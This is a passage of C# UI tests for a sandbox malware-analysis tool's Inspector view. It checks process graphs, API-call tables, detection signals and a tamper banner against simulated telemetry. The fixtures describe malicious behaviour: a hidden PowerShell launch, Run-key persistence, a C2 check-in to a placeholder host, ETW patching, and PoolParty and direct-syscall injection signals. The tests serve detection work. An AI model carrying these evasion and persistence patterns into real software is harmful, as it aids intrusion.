            InspectorFilterPresetItem cryptoPreset = Assert.Single(
                viewModel.Inspector.ActiveTabPresets,
                p => string.Equals(p.Key, "Crypto", StringComparison.Ordinal));
            viewModel.Inspector.ApplyFilterPresetCommand.Execute(cryptoPreset);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(2, viewModel.Inspector.PagedApiEvents.Count);
            Assert.All(viewModel.Inspector.PagedApiEvents, r => Assert.Equal("crypto", r.RawCategory, ignoreCase: true));

            viewModel.Inspector.ClearActiveTabFiltersCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(6, viewModel.Inspector.PagedApiEvents.Count);
            Assert.Empty(viewModel.Inspector.ActiveTabFilterChips);

            // 5. Click the unbacked NtProtectVirtualMemory row in the rendered UI to open the right-side detail drawer!
            Border targetRowBorder = apiItemsControl
                .GetVisualDescendants()
                .OfType<Border>()
                .Single(b => b.Classes.Contains("InspectorRow")
                    && b.DataContext is InspectorApiRow row
                    && row.ApiName == "NtProtectVirtualMemory");
            Point? rowClickPoint = targetRowBorder.TranslatePoint(
                new Point(targetRowBorder.Bounds.Width / 2.0, targetRowBorder.Bounds.Height / 2.0),
                window);
            Assert.NotNull(rowClickPoint);
            window.MouseDown(rowClickPoint.Value, MouseButton.Left, RawInputModifiers.None);
            window.MouseUp(rowClickPoint.Value, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);

            Assert.True(viewModel.Inspector.HasDetailDrawer);
            InspectorDetailViewModel detail = viewModel.Inspector.SelectedDetail!;
            Assert.Equal(BehaviorGraphNodeKind.Api, detail.Kind);
            Assert.Equal("ntdll.dll!NtProtectVirtualMemory", detail.Title);
            Assert.Equal(StatusIconState.Warning, detail.IconState);

            Assert.Contains(detail.Metadata, f => f.Label == Loc.Instance.InspectorColApiName && f.Value == "NtProtectVirtualMemory");
            Assert.Contains(detail.Metadata, f => f.Label == Loc.Instance.InspectorColApiCategory && f.Value == Loc.Instance.InspectorApiCatMemoryInjection);
            Assert.Contains(detail.Metadata, f => f.Label == Loc.Instance.InspectorDetailCallerLabel && f.Value == "<unbacked>");
            Assert.Contains(detail.Metadata, f => f.Label == Loc.Instance.InspectorDetailCallerTierLabel && f.Value == Loc.Instance.InspectorApiCallerTierUnbacked);
            Assert.Contains(detail.Metadata, f => f.Label == Loc.Instance.InspectorColApiResult && f.Value == "0x00000000");
            Assert.Contains("PAGE_EXECUTE_READ", detail.MonospaceText!, StringComparison.Ordinal);
            Assert.Contains("mem_pid3180_rw2rx", detail.MonospaceText!, StringComparison.Ordinal);

            Border detailDrawer = Assert.IsType<Border>(inspectorView.FindControl<Border>("InspectorDetailDrawer"));
            Assert.True(detailDrawer.IsVisible);

            // Capture Light & Dark screenshots with detail drawer open (English).
            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                viewModel.Notifications.Clear();
                CaptureIfRequested(window, captureDir, "inspector-api-detail-en-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "inspector-api-detail-en-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }

            // 6. Live language switch en-US -> zh-CN -> en-US updates table headers, category labels, and open detail drawer live!
            string enHeaderCategory = viewModel.Inspector.ApiHeaderCategory;
            string enDetailHeader = viewModel.Inspector.SelectedDetail!.HeaderTitle;

            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
            viewModel.Inspector.RefreshLocalizedText();
            PumpUi(window);

            Assert.NotEqual(enHeaderCategory, viewModel.Inspector.ApiHeaderCategory);
            Assert.Equal(Loc.Instance.InspectorColApiCategory, viewModel.Inspector.ApiHeaderCategory);
            Assert.NotEqual(enDetailHeader, viewModel.Inspector.SelectedDetail!.HeaderTitle);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                f => f.Label == Loc.Instance.InspectorColApiCategory && f.Value == Loc.Instance.InspectorApiCatMemoryInjection);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                f => f.Label == Loc.Instance.InspectorDetailCallerTierLabel && f.Value == Loc.Instance.InspectorApiCallerTierUnbacked);

            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                CaptureIfRequested(window, captureDir, "inspector-api-detail-zh-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "inspector-api-detail-zh-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }

            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            viewModel.Inspector.RefreshLocalizedText();
            PumpUi(window);
            Assert.Equal(enHeaderCategory, viewModel.Inspector.ApiHeaderCategory);
            Assert.Equal(enDetailHeader, viewModel.Inspector.SelectedDetail!.HeaderTitle);
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task InspectorGraphProcessTreeArtifactsAndApiCrossNavigationWithSecuritySignalsAndTamperBanner()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);

        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddSeconds(-40);
        const string SandboxId = "sb-signals-ux";
        SandvisorStateDocument seedState = CreateSeedState("zh-CN");
        var targetProfile = new SandboxProfile(
            Id: SandboxId,
            Name: "Analysis-Win11-Lab",
            TemplateId: seedState.Templates[0].Id,
            LifecycleMode: LifecycleMode.Persistent,
            ActiveVhdxPath: @"C:\ProgramData\Sandvisor\Sandboxes\sb-signals-ux\disk.vhdx",
            SavedStateFilePath: null,
            Resources: new ResourceQuotaSettings(4, 4096),
            Gpu: new GpuSettings(GpuMode.Disabled),
            Network: new NetworkProfileConfig(NetworkIsolationMode.InternetOnly),
            Redirection: new DeviceRedirectionSettings(),
            SharedFolders: [],
            Snapshots: [],
            BorderAccentHex: "#0066CC",
            PinnedOnHome: false,
            CreatedAtUtc: t0.AddMinutes(-5),
            LastUsedAtUtc: t0,
            EnableBehaviorMonitoring: true,
            EnableApiHooking: true);

        seedState = seedState with { Sandboxes = [targetProfile] };

        RunningSandboxInfo runningInfo = new(
            SandboxId: SandboxId,
            ComputeSystemId: "vm-signals-ux",
            Name: "Analysis-Win11-Lab",
            LifecycleMode: LifecycleMode.Persistent,
            State: SandboxInstanceState.Running,
            ActiveWindowCount: 1,
            ActiveProcessCount: 5,
            LocalRdpTunnelPort: 54120,
            BorderAccentHex: "#0066CC",
            GuestUsername: SandvisorConstants.DefaultGuestUsername,
            ProtectedPasswordBase64: string.Empty,
            StartedAtUtc: t0,
            IsTelemetryEnabled: true,
            IsApiHookingEnabled: true);

        var backend = new RecordingBackendClient(seedState, [runningInfo]);

        List<TelemetryProcessRecord> processes =
        [
            new(1804, 0, "explorer.exe", @"C:\Windows\explorer.exe", @"C:\Windows\Explorer.EXE", t0, IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 1001ul),
            new(4812, 1804, "sv_test_option_a_x64.exe", @"C:\Users\SandboxUser\Desktop\sv_test_option_a_x64.exe", "\"sv_test_option_a_x64.exe\" --full", t0.AddSeconds(2), IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 1002ul, ParentProcessStartKey: 1001ul),
            new(5104, 4812, "notepad.exe", @"C:\Windows\System32\notepad.exe", "notepad.exe", t0.AddSeconds(4), IsAlive: true, ProcessStartKey: 1003ul, ParentProcessStartKey: 1002ul, CreatorProcessId: 4812, CreationMethod: "RemoteThread"),
            new(5512, 4812, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -NoP -W Hidden", t0.AddSeconds(5), IsAlive: true, ProcessStartKey: 1004ul, ParentProcessStartKey: 1002ul),
            new(5240, 1804, "sv_test_go_probe_stripped.exe", @"C:\Users\SandboxUser\Desktop\sv_test_go_probe_stripped.exe", "\"sv_test_go_probe_stripped.exe\" --tls13", t0.AddSeconds(6), ExitedAtUtc: t0.AddSeconds(12), ExitCode: 0, IsAlive: false, ProcessStartKey: 1005ul, ParentProcessStartKey: 1001ul),
        ];

        List<TelemetrySecuritySignal> signals =
        [
            new(1, t0.AddSeconds(3), "DirectSyscallDetected", "SyscallMonitor", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, 98, "Detected direct syscall invocation bypassing ntdll.dll.", null, "sv_test_option_a_x64.exe", 4812, 1002ul, TelemetrySource.UserApiHook),
            new(2, t0.AddSeconds(4), "PoolPartyInjection", "Process", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, 95, "Detected PoolParty remote Windows Thread Pool injection.", null, "sv_test_option_a_x64.exe", 4812, 1002ul, TelemetrySource.UserApiHook),
            new(3, t0.AddSeconds(5), "EtwEventWritePatched", "Integrity", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.HostVerified, 95, "Detected in-memory patching of ntdll!EtwEventWrite.", null, "sv_test_option_a_x64.exe", 4812, 1002ul, TelemetrySource.HostAudit),
            new(4, t0.AddSeconds(6), "RwToRxUnpack", "Memory", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, 90, "Detected RW-to-RX memory unpacking transition.", null, "sv_test_option_a_x64.exe", 4812, 1002ul, TelemetrySource.UserApiHook),
            new(5, t0.AddSeconds(7), "DotNetInMemoryAssembly", "Script", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, 82, "Detected reflective or in-memory .NET assembly loading.", null, "powershell.exe", 5512, 1004ul, TelemetrySource.UserApiHook),
            new(6, t0.AddSeconds(8), "GoTlsCaptured", "GoRuntime", TelemetrySignalSeverity.Medium, TelemetryTrustLevel.GuestReported, 55, "Captured plaintext Go crypto/tls traffic via .gopclntab hook.", null, "sv_test_go_probe_stripped.exe", 5240, 1005ul, TelemetrySource.UserApiHook),
        ];

        List<TelemetryFileEvent> files =
        [
            new(10, t0.AddSeconds(4), "Created", @"C:\Users\SandboxUser\AppData\Local\Temp\stage_config.json", "sv_test_option_a_x64.exe", 4812, 1420, "91f2a0038d74c21e0a4899b120c774d1", CanExtract: true, Source: TelemetrySource.LiveKernel),
            new(11, t0.AddSeconds(7), "Created", @"C:\ProgramData\Sandvisor\Telemetry\sb-signals-ux\memcaptures\dotnet_5512_InMemoryStage2.pe.bin", "powershell.exe", 5512, 75264, "8c3a9f1d44b72e19c8e1204f9a6672b3", CanExtract: true, Source: TelemetrySource.UserApiHook),
        ];

        List<TelemetryRegistryEvent> registry =
        [
            new(20, t0.AddSeconds(5), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "Updater", @"C:\Temp\stage.exe", "sv_test_option_a_x64.exe", 4812, IsPersistence: true),
        ];

        List<TelemetryNetworkEvent> network =
        [
            new(30, t0.AddSeconds(8), "TCP", "198.51.100.42", "c2.example.invalid", 443, "powershell.exe", 5512, IsBlocked: true, BytesSent: 312),
        ];

        List<TelemetryApiEvent> apiEvents =
        [
            new(101, t0.AddSeconds(3), 0x0E01u, "SyscallMonitor", "DirectSyscall", "syscall", "returnRip=0x000001F0411E0052, ssn=0x18, status=STATUS_SUCCESS", "0x00000000", "sv_test_option_a_x64.exe", 4812, 4920, 1002ul, 2u, "<unbacked>", 0x0100u, null, TelemetrySource.UserApiHook),
            new(102, t0.AddSeconds(4), 0x0115u, "Process", "TpAllocWork", "ntdll.dll", "variant=PoolParty-V2, targetPid=5104, ioCompletion=0x1AC", "0x00000000", "sv_test_option_a_x64.exe", 4812, 4920, 1002ul, 1u, "sv_test_option_a_x64.exe+0x34C0", 0x0008u, null, TelemetrySource.UserApiHook),
            new(103, t0.AddSeconds(5), 0x0902u, "Integrity", "EtwEventWrite", "ntdll.dll", "targetExport=ntdll!EtwEventWrite, observedBytes=\"C3 90 90 48 83 EC 58\"", "TAMPERED", "sv_test_option_a_x64.exe", 4812, 4920, 1002ul, 1u, "sv_test_option_a_x64.exe+0x4110", 0x0004u, null, TelemetrySource.UserApiHook),
            new(104, t0.AddSeconds(7), 0x0705u, "Script", "clrjit!compileMethod", "clrjit.dll", "assembly=InMemoryStage2, method=Payload.Run, peSize=73.5 KB", "0x00000000", "powershell.exe", 5512, 5580, 1004ul, 0u, "coreclr.dll", 0x0001u, null, TelemetrySource.UserApiHook),
            new(105, t0.AddSeconds(8), 0x0D01u, "GoRuntime", "GoTlsConnWrite", "go:crypto/tls", "conn=0x000000C00012A000, len=148, preview=\"GET /api/v1/checkin?id=win11-sbx HTTP/1.1\\r\\nHost: telemetry.example\"", "0x00000094", "sv_test_go_probe_stripped.exe", 5240, 5264, 1005ul, 1u, "go:net/http", 0x0001u, null, TelemetrySource.UserApiHook),
        ];

        backend.SetTelemetry(
            SandboxId,
            new SandboxTelemetrySnapshot(
                SandboxId: SandboxId,
                SandboxName: "Analysis-Win11-Lab",
                IsRunning: true,
                CanOfflineScan: false,
                HasOfflineScan: false,
                LastOfflineScanUtc: null,
                Processes: processes,
                Files: files,
                Registry: registry,
                Network: network,
                LastSequence: 105,
                ApiEvents: apiEvents,
                SecuritySignals: signals));

        backend.SetDetectionAnalysis(
            SandboxId,
            new DetectionAnalysisResponse(
                SandboxId: SandboxId,
                BootSeq: 1,
                AnalysisRevision: 1,
                HasData: true,
                IsLegacyUnscored: false,
                CurrentSafetyScore: 22,
                LowestSafetyScore: 22,
                LowestSafetyScoreElapsedSec: 8.0,
                Verdict: DetectionVerdict.Malicious,
                HardCeiling: 30,
                HasCoverageGap: false,
                CoverageGapReason: null,
                ActiveElapsedSec: 10.0,
                BenignRadarAxes: [],
                MaliciousRadarAxes: [new(DetectionRadarAxes.Loader, 88, true)],
                AttckHits: [new("T1055", "Defense Evasion", TelemetrySignalSeverity.Critical, 2, ["f-sig-1", "f-sig-2"])],
                Slices: [],
                Findings:
                [
                    new("f-sig-1", 1, AstaRuleLayer.ApiHook, "SV.Hook.Evasion.DirectSyscall", "DirectSyscall", "g1", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, "Direct syscall", "Unbacked syscall", ["T1106"], 1, t0.AddSeconds(3), t0.AddSeconds(3), "sv_test_option_a_x64.exe", 4812, IsStrong: true, GroupTitle: "直接系统调用", PackId: "api-hooks"),
                    new("f-sig-2", 1, AstaRuleLayer.ApiHook, "SV.Hook.Inject.PoolParty", "PoolParty", "g1", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, "PoolParty injection", "Worker factory injection", ["T1055"], 1, t0.AddSeconds(4), t0.AddSeconds(4), "sv_test_option_a_x64.exe", 4812, IsStrong: true, GroupTitle: "线程池注入", PackId: "api-hooks"),
                    new("f-sig-3", 1, AstaRuleLayer.ApiHook, "SV.Hook.Evasion.EtwPatch", "EtwPatch", "g1", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, "ETW patched", "ntdll!EtwEventWrite patched", ["T1562.006"], 1, t0.AddSeconds(5), t0.AddSeconds(5), "sv_test_option_a_x64.exe", 4812, IsStrong: true, GroupTitle: "ETW 篡改", PackId: "api-hooks"),
                    new("f-sig-4", 1, AstaRuleLayer.Specific, "SV.Chain.Inject.UnbackedMem", "UnbackedMem", "g1", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, "Unbacked execution", "Shellcode execution", ["T1055.012"], 1, t0.AddSeconds(6), t0.AddSeconds(6), "sv_test_option_a_x64.exe", 4812, IsStrong: true, GroupTitle: "无映像内存执行", PackId: "kill-chains"),
                    new("f-sig-5", 1, AstaRuleLayer.ApiHook, "SV.Hook.DotNet.InMemoryAssembly", "DotNetMem", "g2", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, "In-memory .NET", "clrjit!compileMethod", ["T1620"], 1, t0.AddSeconds(7), t0.AddSeconds(7), "powershell.exe", 5512, IsStrong: true, GroupTitle: "内存 .NET 加载", PackId: "api-hooks"),
                ],
                ActiveDecisionModelName: "Built-in Offline Baseline",
                IsUsingOfflineBaseline: true));

        using var rail = new RecordingRailSessionController();
        var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: true, enableBackgroundPolling: false);
        string? captureDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        try
        {
            window.Width = 1220;
            window.Height = 740;
            window.Show();
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            await WaitUntilAsync(() => viewModel.Inspector.AnalysisCurrentScore == 22, window);
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            // 1. Behavior Graph (Scheme 1): red stroke + count=4 on sv_test_option_a_x64, count=0 on Go probe (GoTlsCaptured is informational!).
            BehaviorGraphNode optANode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Label == "sv_test_option_a_x64.exe");
            Assert.True(optANode.IsDanger);
            Assert.Equal(4, optANode.SignalCount);

            BehaviorGraphNode goNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Label == "sv_test_go_probe_stripped.exe");
            Assert.False(goNode.IsDanger);
            Assert.False(goNode.IsWarning);
            Assert.Equal(0, goNode.SignalCount);

            BehaviorGraphEdge injectedEdge = Assert.Single(
                viewModel.Inspector.GraphModel.Edges,
                e => e.SourceId == optANode.Id && e.TargetId.Contains("1003", StringComparison.Ordinal));
            Assert.True(injectedEdge.IsDanger);
            Assert.True(injectedEdge.IsDashed);

            // Click process node -> overlay floating sheet shows synced Detections + View API calls button (zero raw signals section).
            viewModel.Inspector.SelectGraphNode(optANode);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.Equal(4, viewModel.Inspector.SelectedDetail!.Detections.Count);
            Assert.True(viewModel.Inspector.SelectedDetail.CanViewProcessApiCalls);

            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                viewModel.Notifications.Clear();
                CaptureIfRequested(window, captureDir, "ui-inspector-graph-signals-zh-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "ui-inspector-graph-signals-zh-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }

            // 2. Process Tree (Scheme 1): max 2 inline MITRE signal tags + "+2" overflow badge + With signals filter.
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorProcessRow optAProcRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 4812);
            Assert.True(optAProcRow.HasSignalBadge1);
            Assert.True(optAProcRow.HasSignalBadge2);
            Assert.True(optAProcRow.HasOverflowSignals);
            Assert.Equal(2, optAProcRow.OverflowSignalCount);
            Assert.Equal("+2", optAProcRow.OverflowSignalCountText);
            Assert.True(optAProcRow.HasCriticalSignal);

            viewModel.Inspector.SelectProcessRowCommand.Execute(optAProcRow);
            PumpUi(window);
            Assert.True(viewModel.Inspector.SelectedDetail!.CanLocateProcessInGraphOnly);

            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                CaptureIfRequested(window, captureDir, "ui-inspector-processtree-signals-zh-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "ui-inspector-processtree-signals-zh-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }

            InspectorFilterPresetItem withDetectionsPreset = Assert.Single(
                viewModel.Inspector.ActiveTabPresets,
                p => p.Key == "WithDetections");
            viewModel.Inspector.ApplyFilterPresetCommand.Execute(withDetectionsPreset);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(2, viewModel.Inspector.PagedProcesses.Count);
            Assert.False(viewModel.Inspector.CanExpandAllProcesses);
            viewModel.Inspector.ClearActiveTabFiltersCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            // 3. Cross-navigation: Process Detail Drawer -> View API calls -> shared Process Scope chip across Events sub-tabs!
            viewModel.Inspector.ViewSelectedProcessApiCallsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsTabApi);
            Assert.Equal(3, viewModel.Inspector.PagedApiEvents.Count);
            Assert.True(viewModel.Inspector.HasEventsProcessScope);

            // Clear Process Scope and verify API category chip filtering works cleanly.
            viewModel.Inspector.ClearEventsProcessScopeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            InspectorApiCategoryChip cryptoChip = Assert.Single(viewModel.Inspector.ApiCategoryChips, c => c.Key == InspectorSignalTaxonomy.CategoryCrypto);
            viewModel.Inspector.SelectApiCategoryChipCommand.Execute(cryptoChip);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorApiRow goTlsRow = Assert.Single(viewModel.Inspector.PagedApiEvents);
            Assert.Equal("GoTlsConnWrite", goTlsRow.ApiName);
            Assert.Equal(Loc.Instance.InspectorApiCatCrypto, goTlsRow.CategoryDisplay);

            // Verify real unquoted TLV v2 commas, semicolons, empty values, and escaped trailing backslashes parse cleanly.
            InspectorSignalTaxonomy.ParsedApiArguments trickyTlv = InspectorSignalTaxonomy.ParseStructuredArguments(
                "url=https://c2.example/?a=1;b=2, path=\"C:\\\\Temp\\\\\", empty=, preview=GET /x HTTP/1.1, Accept: text/html, application/json");
            Assert.Equal(3, trickyTlv.Pairs.Count);
            Assert.Equal("https://c2.example/?a=1;b=2", trickyTlv.Pairs[0].Value);
            Assert.Equal("C:\\\\Temp\\\\", trickyTlv.Pairs[1].Value);
            Assert.Equal("—", trickyTlv.Pairs[2].Value);
            Assert.Equal("GET /x HTTP/1.1, Accept: text/html, application/json", trickyTlv.PreviewText);

            // Click GoTlsConnWrite -> Drawer parses structured TLV arguments AND extracts plaintext preview!
            viewModel.Inspector.SelectApiRowCommand.Execute(goTlsRow);
            PumpUi(window);
            InspectorDetailViewModel goDetail = viewModel.Inspector.SelectedDetail!;
            Assert.True(goDetail.HasParsedArguments);
            Assert.Equal(2, goDetail.ParsedArguments.Count);
            Assert.True(goDetail.HasPreviewBlock);
            Assert.Contains("GET /api/v1/checkin", goDetail.PreviewText!, StringComparison.Ordinal);
            Assert.True(goDetail.CanLocateProcessInTree);
            Assert.True(goDetail.CanLocateProcessInGraph);

            // Switch back to All category for full API table + TLV detail screenshot.
            InspectorApiCategoryChip allChip = Assert.Single(viewModel.Inspector.ApiCategoryChips, c => c.Key == InspectorSignalTaxonomy.CategoryAll);
            viewModel.Inspector.SelectApiCategoryChipCommand.Execute(allChip);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            viewModel.Inspector.SelectApiRowCommand.Execute(Assert.Single(viewModel.Inspector.PagedApiEvents, r => r.ApiName == "GoTlsConnWrite"));
            PumpUi(window);

            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                CaptureIfRequested(window, captureDir, "ui-inspector-api-tlv-zh-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "ui-inspector-api-tlv-zh-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }

            // 4. Artifacts tab: Memory capture badge & Locate triggering API action!
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorArtifactRow memArtifact = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.IsMemoryCapture);
            Assert.Contains("InMemoryStage2", memArtifact.FileName, StringComparison.Ordinal);
            viewModel.Inspector.SelectArtifactRowCommand.Execute(memArtifact);
            PumpUi(window);
            Assert.True(viewModel.Inspector.SelectedDetail!.CanLocateTriggeringApi);

            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                CaptureIfRequested(window, captureDir, "ui-inspector-artifacts-memcapture-zh-light.png");
            }

            // 5. Tampered Banner (distinct from Unresponsive!) + View tamper events action!
            backend.SetTelemetry(
                SandboxId,
                new SandboxTelemetrySnapshot(
                    SandboxId: SandboxId,
                    SandboxName: "Analysis-Win11-Lab",
                    IsRunning: true,
                    CanOfflineScan: false,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes: processes,
                    Files: files,
                    Registry: registry,
                    Network: network,
                    LastSequence: 106,
                    AgentHealth: GuestAgentHealth.Tampered,
                    ApiEvents: apiEvents,
                    SecuritySignals: signals));
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            Assert.True(viewModel.Inspector.ShowAgentTamperedBanner);
            Assert.False(viewModel.Inspector.ShowAgentUnresponsiveBanner);
            Assert.False(viewModel.Inspector.CanExtractAllArtifacts);
            Assert.Equal(Loc.Instance.AgentTamperedShort, viewModel.Inspector.SelectedStatusLabel);

            viewModel.Inspector.ViewTamperEventsFromBannerCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsTabApi);
            Assert.Contains(
                viewModel.Inspector.ActiveTabFilterChips,
                c => string.Equals(c.Condition.Field, "Flagged", StringComparison.OrdinalIgnoreCase)
                     && string.Equals(c.Condition.Value, "true", StringComparison.OrdinalIgnoreCase));
            Assert.Equal(InspectorSignalTaxonomy.CategorySystem, viewModel.Inspector.ActiveApiCategoryKey);
            Assert.Equal(2, viewModel.Inspector.PagedApiEvents.Count);

            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                CaptureIfRequested(window, captureDir, "ui-inspector-tampered-banner-zh-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "ui-inspector-tampered-banner-zh-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task InspectorOverviewShowcaseRealExplorerIconsMicroMetricsAndTwoLevelNavigation()
    {
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");
        string tempRoot = Path.Combine(Path.GetTempPath(), $"SandvisorInspectorOverviewUi_{Guid.NewGuid():N}");
        string iconCacheDir = Path.Combine(tempRoot, "icon-cache");
        string samplesDir = Path.Combine(tempRoot, "samples");
        string sampleFolder = Path.Combine(samplesDir, "Unverified_Plugin_Src");
        string samplePdf = Path.Combine(samplesDir, "Q4_Contract_Review.pdf");
        string sampleZip = Path.Combine(samplesDir, "invoice_batch_2026.zip");
        string sampleScript = Path.Combine(samplesDir, "fetch_report.ps1");
        string sampleTxt = Path.Combine(samplesDir, "mystery_drop.txt");
        string notepadExe = Path.Combine(Environment.SystemDirectory, "notepad.exe");
        string cmdExe = Path.Combine(Environment.SystemDirectory, "cmd.exe");
        Directory.CreateDirectory(sampleFolder);
        await File.WriteAllTextAsync(samplePdf, "%PDF-1.4\n%test");
        await File.WriteAllTextAsync(sampleZip, "PK");
        await File.WriteAllTextAsync(sampleScript, "Write-Output 'hi'");
        await File.WriteAllTextAsync(sampleTxt, "sample");

        try
        {
            DateTimeOffset now = DateTimeOffset.UtcNow;
            var baseImage = new BaseImageRecord(
                Id: "img-win11",
                Name: "Windows 11 Pro 24H2",
                EditionName: "Windows 11 Pro",
                VhdxPath: @"C:\Mock\base.vhdx",
                VirtualSizeBytes: 64L * 1024 * 1024 * 1024,
                FileSizeBytes: 14L * 1024 * 1024 * 1024,
                GuestUsername: "admin",
                ProtectedPasswordBase64: "mock",
                CreatedAtUtc: now.AddDays(-10),
                GuestEnvironmentVersion: GuestEnvironmentCompatibility.CurrentBaseImageFormatVersion);

            var defaultTpl = new SoftwareTemplateRecord(
                Id: "tpl-default",
                Name: "Windows 11 Default",
                Description: string.Empty,
                BaseImageId: baseImage.Id,
                VhdxPath: @"C:\Mock\tpl-default.vhdx",
                InstalledSoftware: [],
                IsSealedReadOnly: true,
                CreatedAtUtc: now.AddDays(-5),
                UpdatedAtUtc: now.AddDays(-5),
                TemplateEnvironmentVersion: GuestEnvironmentCompatibility.CurrentTemplateEnvironmentVersion);

            var devTpl = defaultTpl with { Id = "tpl-dev", Name = "Dev Sandbox" };
            var isolatedTpl = defaultTpl with { Id = "tpl-offline", Name = "Offline Analysis" };

            static SandboxProfile MakeProfile(
                string id,
                string name,
                string templateId,
                DateTimeOffset lastUsed,
                string? launchPath,
                bool? launchIsDir,
                bool monitoring = true) =>
                new(
                    Id: id,
                    Name: name,
                    TemplateId: templateId,
                    LifecycleMode: LifecycleMode.Persistent,
                    ActiveVhdxPath: $@"C:\Mock\{id}.vhdx",
                    SavedStateFilePath: null,
                    Resources: new ResourceQuotaSettings(),
                    Gpu: new GpuSettings(GpuMode.Disabled),
